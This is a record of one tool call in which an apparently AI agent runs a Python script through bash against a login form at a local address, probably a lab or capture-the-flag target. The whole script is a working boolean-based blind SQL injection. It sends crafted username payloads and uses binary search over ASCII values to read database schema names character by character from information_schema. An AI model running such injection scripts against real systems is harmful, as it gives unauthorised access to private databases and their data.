# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport urllib.request, urllib.parse\n\ndef q(payload):\n    data=urllib.parse.urlencode({'username':payload,'password':'xAAAAAAAA','submit':'submit'}).encode()\n    return 'password' in urllib.request.urlopen(urllib.request.Request('http://127.0.0.1:32827/index.php',data=data),timeout=10).read().decode()\n\n# 查询其他 schema 的表（mysql.db / information_schema.schemata）\ndef extract(expr, maxlen=150):\n    s=''\n    for pos in range(1,maxlen+1):\n        if not q(f\"admin' AND ASCII(SUBSTRING({expr},{pos},1))\u003e0 AND '1'='1\"):\n            break\n        lo,hi=32,126\n        while lo\u003chi:\n            mid=(lo+hi)//2\n            if q(f\"admin' AND ASCII(SUBSTRING({expr},{pos},1))\u003e{mid} AND '1'='1\"):\n                lo=mid+1\n            else:\n                hi=mid\n        s+=chr(lo)\n    return s\n\nprint('SCHEMAS:', extract(\"(SELECT GROUP_CONCAT(schema_name) FROM information_schema.schemata)\"))\nEOF","timeout":180},"identifier":"extract_schemas"}
```

